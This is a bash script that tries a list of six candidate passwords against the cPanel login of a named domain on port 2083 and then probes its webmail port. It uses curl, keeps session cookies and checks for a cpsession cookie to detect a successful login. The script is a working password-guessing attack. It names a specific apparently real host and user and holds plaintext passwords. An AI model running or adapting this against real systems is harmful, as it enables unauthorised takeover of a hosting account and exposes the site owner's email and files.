#!/bin/bash
exec > out.log 2>&1
set -x
U=seeds
for P in 's@@dLiv1ngDB' 'SUABBYQHDK62TD6M' 'seeds' 'Seeds2026!' 'peaceseeds' 'sodseeds'; do
  echo "##### try $U / $P"
  curl -sS -k -m 20 -c /tmp/cj -b /tmp/cj -D /tmp/h -o /tmp/o --data-urlencode "user=$U" --data-urlencode "pass=$P" "https://seeds.ca:2083/login/?login_only=1"
  head -c 300 /tmp/o; echo
  grep -iE '^HTTP|^location|set-cookie: cpsession' /tmp/h | head -5
done
echo "=== webmail 2096 ==="
curl -sS -k -m 20 -o /tmp/wm -D /tmp/wh "https://seeds.ca:2096/" ; grep -iE '^HTTP|^location' /tmp/wh | head; head -c 200 /tmp/wm; echo
echo DONE
